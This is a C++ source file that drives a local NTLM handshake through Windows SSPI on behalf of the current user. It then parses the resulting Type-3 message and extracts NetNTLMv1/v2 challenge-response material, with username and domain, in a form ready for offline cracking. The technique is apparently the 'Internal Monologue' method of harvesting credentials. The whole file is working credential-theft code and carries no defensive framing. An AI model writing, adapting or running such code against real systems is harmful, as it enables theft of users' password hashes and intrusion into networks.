#include <string>
#include <windows.h>
#include "server.h"

#include <cstdint>
#include <vector>
#include <stdexcept>

static inline uint16_t rd16(const uint8_t* p) {
	return (uint16_t)p[0] | ((uint16_t)p[1] << 8);
}
static inline uint32_t rd32(const uint8_t* p) {
	return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

struct SecBufHdr { uint16_t len, maxlen; uint32_t off; };

static inline bool read_sb(const uint8_t* base, size_t sz, size_t at, SecBufHdr& out) {
	if (at + 8 > sz) return false;
	out.len = rd16(base + at);
	out.maxlen = rd16(base + at + 2);
	out.off = rd32(base + at + 4);
	if (out.maxlen < out.len) return false;
	if (out.len && (uint64_t)out.off + out.len > sz) return false;
	return true;
}

static inline bool slice(const uint8_t* base, size_t sz, const SecBufHdr& h, std::vector<uint8_t>& out) {
	out.clear();
	if (!h.len) return true;
	if ((uint64_t)h.off + h.len > sz) return false;
	out.assign(base + h.off, base + h.off + h.len);
	return true;
}

/*
// --- helpers (put near top of server.cpp or in mysecurity.cpp and include) ---
#ifndef SECBUFFER_ATTRMASK
#define SECBUFFER_ATTRMASK 0xF0000000
#endif

static inline SecBuffer* FindFirstBufferOfType(SecBufferDesc& desc, unsigned wantedType) {
	for (ULONG i = 0; i < desc.cBuffers; ++i) {
		const unsigned eff = (desc.pBuffers[i].BufferType & ~SECBUFFER_ATTRMASK);
		if (eff == wantedType && desc.pBuffers[i].pvBuffer && desc.pBuffers[i].cbBuffer)
			return &desc.pBuffers[i];
	}
	return nullptr;
}

static inline void FreeAllSspiBuffers(SecBufferDesc& desc) {
	for (ULONG i = 0; i < desc.cBuffers; ++i) {
		if (desc.pBuffers[i].pvBuffer && desc.pBuffers[i].BufferType != SECBUFFER_EMPTY) {
			FreeContextBuffer(desc.pBuffers[i].pvBuffer);
			desc.pBuffers[i].pvBuffer = nullptr;
			desc.pBuffers[i].cbBuffer = 0;
		}
	}
}
*/

struct Type3Parsed {
	std::vector<uint8_t> lm;          // LM/LMv2 response (often 0)
	std::vector<uint8_t> nt;          // NT/NTLMv2 response
	std::vector<uint8_t> enc_sesskey; // encrypted random session key (optional)
	uint32_t flags = 0;

	bool is_ntlmv2 = false;           // NT starts with 16-byte HMAC + 0x01010000
	std::vector<uint8_t> nt_hmac;     // first 16 bytes (if v2)
	std::vector<uint8_t> nt_blob;     // rest of NT response (if v2)
};

static bool parse_type3_nothrow(const uint8_t* buf, size_t len, Type3Parsed& out) {
	out = Type3Parsed{};
	static const uint8_t sig[8] = { 'N','T','L','M','S','S','P',0x00 };
	if (len < 64) return false;
	if (std::memcmp(buf, sig, 8) != 0) return false;
	if (rd32(buf + 8) != 3) return false; // not Type 3

	SecBufHdr lm{}, nt{}, dom{}, usr{}, wk{}, esk{};
	if (!read_sb(buf, len, 12, lm)) return false;
	if (!read_sb(buf, len, 20, nt)) return false;
	if (!read_sb(buf, len, 28, dom)) return false; // kept for completeness
	if (!read_sb(buf, len, 36, usr)) return false;
	if (!read_sb(buf, len, 44, wk))  return false;
	if (!read_sb(buf, len, 52, esk)) return false;

	out.flags = rd32(buf + 60);

	if (!slice(buf, len, lm, out.lm)) return false;
	if (!slice(buf, len, nt, out.nt)) return false;
	if (!slice(buf, len, esk, out.enc_sesskey)) return false;

	// Heuristic: NTLMv2 if NT >= 20 and bytes 16..19 == 01 01 00 00
	if (out.nt.size() >= 20 &&
		out.nt[16] == 0x01 && out.nt[17] == 0x01 &&
		out.nt[18] == 0x00 && out.nt[19] == 0x00)
	{
		out.is_ntlmv2 = true;
		out.nt_hmac.assign(out.nt.begin(), out.nt.begin() + 16);
		out.nt_blob.assign(out.nt.begin() + 16, out.nt.end());
	}
	return true;
}

Hash* DoAuthentication()
{
	SECURITY_STATUS   	ss;
	DWORD 			  	cbIn;
	DWORD		      	cbOut;
	DWORD 			  	g_cbMaxMessage;
	BOOL              	done = FALSE;
	BOOL		      	fDone = FALSE;
	BOOL              	fNewConversation = TRUE;
	TimeStamp         	Lifetime;
	PSecPkgInfoA	  	pkgInfo;
	CredHandle        	hcred;
	CredHandle 	      	hCcred;
	struct _SecHandle 	hctxt;
	struct _SecHandle 	hCctxt;
	PBYTE 			  	g_pInBuf = NULL;
	PBYTE 			  	g_pOutBuf = NULL;
	SEC_CHAR          	g_lpPackageName[1024];
	PBYTE				nonce, clientnonce, lmhash, nthash;
	PCHAR pDomain = NULL;
	PCHAR pUserName = NULL;
	DWORD cbUserName = 0;
	std::string output = "";

	lstrcpynA(g_lpPackageName, "NTLM", 5);
	ss = QuerySecurityPackageInfoA(g_lpPackageName, &pkgInfo);
	if (!SEC_SUCCESS(ss)) {
		printf("Fail1\n");
		return NULL;
	}

	g_cbMaxMessage = pkgInfo->cbMaxToken;
	FreeContextBuffer(pkgInfo);
	g_pInBuf = (PBYTE)malloc(g_cbMaxMessage);
	g_pOutBuf = (PBYTE)malloc(g_cbMaxMessage);

	if (NULL == g_pInBuf || NULL == g_pOutBuf) {
		printf("Fail2\n");
		return NULL;
	}

	ss = AcquireCredentialsHandleA(NULL, g_lpPackageName, SECPKG_CRED_INBOUND, NULL, NULL, NULL, NULL, &hcred, &Lifetime);

	if (!SEC_SUCCESS(ss)) {
		printf("Fail3\n");
		return NULL;
	}
	cbOut = g_cbMaxMessage;

	if (!GenClientContext(NULL, 0, g_pOutBuf, &cbOut, &fDone, (char*)"NTLM", &hCcred, &hCctxt))
	{
		printf("Fail4\n");
		return NULL;
	}

	memcpy(g_pInBuf, g_pOutBuf, cbOut);
	cbIn = cbOut;
	cbOut = g_cbMaxMessage;

	if (!GenServerContext(g_pInBuf, cbIn, g_pOutBuf, &cbOut, &done, fNewConversation, &hcred, &hctxt)) {
		printf("Fail5\n");
		return NULL;
	}

	fNewConversation = FALSE;

	memcpy(g_pInBuf, g_pOutBuf, cbOut);
	cbIn = cbOut;
	cbOut = g_cbMaxMessage;

	nonce = (PBYTE)malloc(16);
	memcpy(nonce, (void*)&g_pOutBuf[24], 8);

	if (!GenClientContext(g_pInBuf, cbIn, g_pOutBuf, &cbOut, &fDone, (char*)"NTLM", &hCcred, &hCctxt))
	{
		printf("Fail6\n");
		return NULL;
	}

	GetUserNameExA(NameSamCompatible, pDomain, &cbUserName);
	pDomain = (PCHAR)malloc(cbUserName + 1);
	GetUserNameExA(NameSamCompatible, pDomain, &cbUserName);
	pUserName = strchr(pDomain, '\\');
	*(char*)pUserName = 0;

	// g_pOutBuf contains the Type-3; use the actual size 'cbOut' from the last GenClientContext
	printf("%s", HextoString(cbOut, g_pOutBuf).c_str());

	Hash* hash = nullptr;
	Type3Parsed t3{};
	if (!parse_type3_nothrow(g_pOutBuf, cbOut, t3)) {
		fprintf(stderr, "Type-3 parse failed\n");
		// fall back or return
		return nullptr;
	}

	// 'nonce' = 8-byte server challenge you already captured from Type-2
	if (t3.is_ntlmv2) {
		// NetNTLMv2
		hash = new Hash(pUserName + 1, pDomain);

		std::string s_nonce = HextoString(8, nonce);
		std::string s_hmac = HextoString((int)t3.nt_hmac.size(), t3.nt_hmac.data());
		std::string s_blob = HextoString((int)t3.nt_blob.size(), t3.nt_blob.data());

		hash->setNTLMv2(s_nonce, s_blob, s_hmac);
	}
	else if (t3.nt.size() == 24 && t3.lm.size() == 24) {
		// NetNTLMv1
		hash = new Hash(pUserName + 1, pDomain);

		std::string s_nonce = HextoString(8, nonce);
		std::string s_lm = HextoString(24, t3.lm.data());
		std::string s_nt = HextoString(24, t3.nt.data());

		hash->setNTLM(s_nonce, s_lm, s_nt);
	}
	else {
		fprintf(stderr, "Unsupported NTLM response shape: LM=%zu NT=%zu\n",
			t3.lm.size(), t3.nt.size());
		return nullptr;
	}

	free(pDomain);

	return hash;
}

BOOL GenServerContext(BYTE* pIn, DWORD cbIn, BYTE* pOut, DWORD* pcbOut, BOOL* pfDone, BOOL fNewConversation, CredHandle* hcred, struct _SecHandle* hctxt)
{
	SECURITY_STATUS   ss;
	TimeStamp         Lifetime;
	SecBufferDesc     OutBuffDesc;
	SecBuffer         OutSecBuff;
	SecBufferDesc     InBuffDesc;
	SecBuffer         InSecBuff;
	ULONG             Attribs = 0;

	OutBuffDesc.ulVersion = 0;
	OutBuffDesc.cBuffers = 1;
	OutBuffDesc.pBuffers = &OutSecBuff;

	OutSecBuff.cbBuffer = *pcbOut;
	OutSecBuff.BufferType = SECBUFFER_TOKEN;
	OutSecBuff.pvBuffer = pOut;

	InBuffDesc.ulVersion = 0;
	InBuffDesc.cBuffers = 1;
	InBuffDesc.pBuffers = &InSecBuff;

	InSecBuff.cbBuffer = cbIn;
	InSecBuff.BufferType = SECBUFFER_TOKEN;
	InSecBuff.pvBuffer = pIn;

	ss = AcceptSecurityContext(hcred, fNewConversation ? NULL : hctxt, &InBuffDesc, Attribs, SECURITY_NATIVE_DREP, hctxt, &OutBuffDesc, &Attribs, &Lifetime);

	if (!SEC_SUCCESS(ss))
	{
		fprintf(stderr, "AcceptSecurityContext failed: 0x%08x\n", ss);
		return FALSE;
	}
	*pcbOut = OutSecBuff.cbBuffer;
	*pfDone = !((SEC_I_CONTINUE_NEEDED == ss) || (SEC_I_COMPLETE_AND_CONTINUE == ss));
	return TRUE;
}


BOOL GenClientContext(BYTE* pIn, DWORD cbIn, BYTE* pOut, DWORD* pcbOut, BOOL* pfDone, SEC_CHAR* pszTarget, CredHandle* hCred, struct _SecHandle* hCtxt)
{
	SECURITY_STATUS   ss;
	TimeStamp         Lifetime;
	SecBufferDesc     OutBuffDesc;
	SecBuffer         OutSecBuff;
	SecBufferDesc     InBuffDesc;
	SecBuffer         InSecBuff;
	ULONG             ContextAttributes;
	SEC_CHAR	      lpPackageName[1024];
	_SEC_WINNT_AUTH_IDENTITY_A	auth_data;
	PCHAR pUserName = NULL;
	PCHAR pDomain = NULL;
	DWORD cbUserName = 0;
	DWORD dw;


	if (NULL == pIn)
	{
		GetUserNameExA(NameSamCompatible, pDomain, &cbUserName);
		pDomain = (PCHAR)malloc(cbUserName);
		GetUserNameExA(NameSamCompatible, pDomain, &cbUserName);

		pUserName = strchr(pDomain, '\\');
		*(char*)pUserName = 0;

		auth_data.Domain = (unsigned char*)pDomain;
		auth_data.User = (unsigned char*)(pUserName + 1);

		auth_data.UserLength = strlen((char*)auth_data.User);
		auth_data.DomainLength = strlen((char*)auth_data.Domain);
		auth_data.Password = NULL;
		auth_data.PasswordLength = 0;
		auth_data.Flags = SEC_WINNT_AUTH_IDENTITY_ANSI;

		lstrcpynA(lpPackageName, "NTLM", 5);
		ss = AcquireCredentialsHandleA(NULL, lpPackageName, SECPKG_CRED_OUTBOUND, NULL, &auth_data, NULL, NULL, hCred, &Lifetime);
		if (!(SEC_SUCCESS(ss))) {
			free(pDomain);
			return FALSE;
		}

		free(pDomain);
	}

	OutBuffDesc.ulVersion = 0;
	OutBuffDesc.cBuffers = 1;
	OutBuffDesc.pBuffers = &OutSecBuff;

	OutSecBuff.cbBuffer = *pcbOut;
	OutSecBuff.BufferType = SECBUFFER_TOKEN;
	OutSecBuff.pvBuffer = pOut;

	if (pIn)
	{
		InBuffDesc.ulVersion = 0;
		InBuffDesc.cBuffers = 1;
		InBuffDesc.pBuffers = &InSecBuff;

		InSecBuff.cbBuffer = cbIn;
		InSecBuff.BufferType = SECBUFFER_TOKEN;
		InSecBuff.pvBuffer = pIn;
		ss = InitializeSecurityContextA(hCred, hCtxt, pszTarget, ISC_REQ_CONFIDENTIALITY, 0, SECURITY_NATIVE_DREP, &InBuffDesc, 0, hCtxt, &OutBuffDesc, &ContextAttributes, &Lifetime);
	}
	else
	{
		ss = InitializeSecurityContextA(hCred, NULL, pszTarget, ISC_REQ_CONFIDENTIALITY, 0, SECURITY_NATIVE_DREP, NULL, 0, hCtxt, &OutBuffDesc, &ContextAttributes, &Lifetime);
	}

	if (!SEC_SUCCESS(ss)) {
		return FALSE;
	}

	*pcbOut = OutSecBuff.cbBuffer;
	*pfDone = !((SEC_I_CONTINUE_NEEDED == ss) || (SEC_I_COMPLETE_AND_CONTINUE == ss));
	return TRUE;
}


Hash::Hash(char* username, char* computer)
{
	this->username = std::string(username);
	this->computer = std::string(computer);
}

void Hash::setNTLMv2(std::string nonce, std::string client_nonce, std::string nthash)
{
	this->type = 2;
	this->nonce = nonce;
	this->client_nonce = client_nonce;
	this->nthash = nthash;
}

void Hash::setNTLM(std::string nonce, std::string lmhash, std::string nthash)
{
	this->type = 1;
	this->nonce = nonce;
	this->lmhash = lmhash;
	this->nthash = nthash;
}